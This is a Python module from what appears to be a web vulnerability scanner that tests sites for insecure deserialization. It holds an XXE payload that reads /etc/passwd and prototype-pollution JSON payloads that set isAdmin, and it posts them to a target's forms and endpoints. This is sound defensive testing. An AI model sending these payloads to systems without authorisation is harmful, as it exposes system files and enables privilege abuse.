"""
Insecure Deserialization Testing Module
Tests for OWASP A08:2021 - Software and Data Integrity Failures
"""

import logging
import base64
from typing import List
from security_scanner import ScanResult

logger = logging.getLogger(__name__)


def test_deserialization(
    target_url: str, session, forms: List, crawled_urls: List[str], intensity: str
) -> List[ScanResult]:
    """
    Test for insecure deserialization vulnerabilities

    Tests:
    - Python pickle exploitation indicators
    - JSON deserialization issues
    - XML External Entity (XXE) vulnerabilities
    """
    findings = []

    logger.info("Testing for insecure deserialization")

    try:
        # Test 1: Python Pickle Detection
        # Check for pickle indicators in cookies or responses
        try:
            response = session.get(target_url, timeout=10, verify=False)

            # Check cookies for pickle patterns
            for cookie in session.cookies:
                cookie_value = cookie.value
                try:
                    # Try to detect base64-encoded pickle
                    if len(cookie_value) > 20:
                        decoded = base64.b64decode(cookie_value)
                        # Pickle magic bytes: \x80\x03 or \x80\x04
                        if decoded.startswith(b"\x80\x03") or decoded.startswith(
                            b"\x80\x04"
                        ):
                            findings.append(
                                ScanResult(
                                    vuln_type="Insecure Deserialization",
                                    severity="CRITICAL",
                                    title=(
                                        "Insecure Python Pickle "
                                        "Deserialization Detected"
                                    ),
                                    description=(
                                        "The application uses Python pickle "
                                        "for serialization, which is "
                                        "inherently unsafe and can lead to "
                                        "remote code execution."
                                    ),
                                    affected_url=target_url,
                                    proof_of_concept=(
                                        f"Cookie: {cookie.name}\nPickle magic "
                                        f"bytes detected in serialized data"
                                    ),
                                    remediation=(
                                        "1. NEVER use pickle for untrusted "
                                        "data\n"
                                        "2. Replace pickle with JSON\n"
                                        "3. Use cryptographic signing\n"
                                        "4. Implement input validation\n"
                                        "5. Sandboxed environment"
                                    ),
                                    cvss_score=9.8,
                                    cwe_id="CWE-502",
                                )
                            )
                except BaseException:
                    pass
        except BaseException:
            pass

        # Test 2: XXE (XML External Entity) Vulnerability
        if intensity in ["active", "aggressive"]:
            xxe_payload = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>"""

            # Test XXE on forms that might accept XML
            for form in forms[:2]:
                try:
                    # Check if any form might accept XML
                    for input_field in form.get("inputs", []):
                        if input_field.get("type") in ["text", "textarea"]:
                            form_data = {input_field["name"]: xxe_payload}
                            response = session.post(
                                form["url"], data=form_data, timeout=5, verify=False
                            )

                            # Check for XXE indicators
                            if "root:" in response.text or "/bin/bash" in response.text:
                                findings.append(
                                    ScanResult(
                                        vuln_type="Insecure Deserialization",
                                        severity="HIGH",
                                        title=(
                                            "XML External Entity (XXE) " "Injection"
                                        ),
                                        description=(
                                            "The application is vulnerable to "
                                            "XXE attacks, which can expose "
                                            "sensitive files."
                                        ),
                                        affected_url=form["url"],
                                        proof_of_concept=(
                                            f"Form field: "
                                            f'{input_field["name"]}\nXXE '
                                            f"payload processed, file "
                                            f"contents "
                                            f"exposed"
                                        ),
                                        remediation=(
                                            "1. Disable XML external entity "
                                            "processing\n"
                                            "2. Use simple data formats\n"
                                            "3. Patch XML processors\n"
                                            "4. Whitelist input validation\n"
                                            "5. Input sanitization"
                                        ),
                                        cvss_score=7.5,
                                        cwe_id="CWE-611",
                                    )
                                )
                                break
                except BaseException:
                    continue

        # Test 3: JSON Deserialization Issues
        # Look for common patterns that might indicate unsafe deserialization
        try:
            # Test with malformed JSON to see error responses
            test_payloads = [
                '{"__proto__": {"isAdmin": true}}',  # Prototype pollution
                '{"constructor": {"prototype": {"isAdmin": true}}}',
            ]

            for payload in test_payloads[: 1 if intensity == "passive" else 2]:
                try:
                    response = session.post(
                        target_url,
                        json=payload,
                        headers={"Content-Type": "application/json"},
                        timeout=5,
                        verify=False,
                    )

                    # Look for indicators of unsafe processing
                    if "isAdmin" in response.text and response.status_code not in [
                        400,
                        422,
                    ]:
                        findings.append(
                            ScanResult(
                                vuln_type="Insecure Deserialization",
                                severity="MEDIUM",
                                title="Potential JSON Deserialization Issue",
                                description=(
                                    "The application may be vulnerable to "
                                    "prototype pollution or unsafe JSON "
                                    "deserialization."
                                ),
                                affected_url=target_url,
                                proof_of_concept=(
                                    f"Payload: {payload}\nApplication "
                                    f"processed malicious JSON properties"
                                ),
                                remediation=(
                                    "1. Validate and sanitize all JSON "
                                    "input\n"
                                    "2. Use schema validation for JSON "
                                    "data\n"
                                    "3. Avoid eval() or dynamic "
                                    "execution\n"
                                    "4. Implement proper input filtering\n"
                                    "5. Use safe JSON parsing libraries"
                                ),
                                cvss_score=6.5,
                                cwe_id="CWE-915",
                            )
                        )
                        break
                except BaseException:
                    continue
        except BaseException:
            pass

    except Exception as e:
        logger.error(f"Deserialization testing failed: {e}")

    return findings
